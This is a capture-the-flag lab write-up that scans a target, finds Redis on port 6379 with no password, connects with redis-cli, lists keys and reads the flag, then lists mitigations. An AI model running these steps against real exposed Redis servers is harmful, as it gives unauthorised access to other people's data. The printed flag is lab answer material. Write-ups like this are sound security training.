### Metadata
- **IP Address** => 10.129.136.187
- **OS** => Linux (Redis Service)
- **Difficulty** => Very Easy
- **Date** => 23/12/2026
- **Status** => Pwnd
## 1. Reconnaisance

### Port Scanning
```bash
nmap -Pn -p- -sC -sV --min-rate 5000 10.129.136.187 -oN ports.txt
```
##### Results
<table>
<tr>
<th>Port</th>
<th>State</th>
<th>Service</th>
<th>Version</th>
</tr>
<tr>
<td>6379</td>
<td>Open</td>
<td>Redis</td>
<td>5.0.7</td>
</tr>
</table>

### Service Enumeration
- Identified redis listening at port 6379, and it does not require authentication.

## 2. Initial Access
### Connect to redis

```bash
redis-cli -h 10.129.136.187
```

### Enumerate databases

```bash
10.129.136.187:6379> SELECT 0
OK
```
### Enumerate Keys 
```bash
10.129.136.187:6379> KEYS *
1) "flag"
2) "temp"
3) "stor"
4) "numb"

```
### Retrieve Flag

```bash
10.129.136.187:6379> get flag
"03e1d2b376c37ab3f5319922053953eb"
```


## 3. Lessons Learned
- Redis with no `requirepass` exposes all data unauthenticated
- Mitigation: bind to localhost, set `requirepass`, use ACLs/firewalls
